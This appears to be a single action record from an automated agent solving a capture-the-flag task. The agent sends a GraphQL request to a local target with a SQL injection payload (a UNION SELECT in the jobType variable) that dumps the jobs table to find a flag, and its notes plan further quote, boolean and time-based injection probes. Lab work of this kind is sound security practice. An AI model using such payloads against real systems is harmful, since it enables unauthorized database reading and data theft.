# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: UNION SELECT jobs表全部行定位flag

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, success when jobs array contains multiple rows; look for flag{...} in any field","directly_call_identifier":"dump_jobs_all_rows","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"{\"query\":\"query($t: String!) { jobs(jobType: $t) { id name type description } }\",\"variables\":{\"t\":\"1' UNION SELECT id,name,type,description FROM jobs--\"}}","content-type":"application/json","https":"auto","method":"POST","redirect-times":0,"show-request":"no","timeout":15,"url":"http://127.0.0.1:32823/graphql/"},"human_readable_thought":"UNION SELECT jobs表全部行定位flag","identifier":"dump_jobs_all_rows","next_movements":[{"content":"对GraphQL查询jobs(jobType:String!)参数执行SQLi探测(单引号/UNION/布尔/时间)提取flag","id":"sqli_jobtype_param","op":"doing"}],"server_name":""}
```

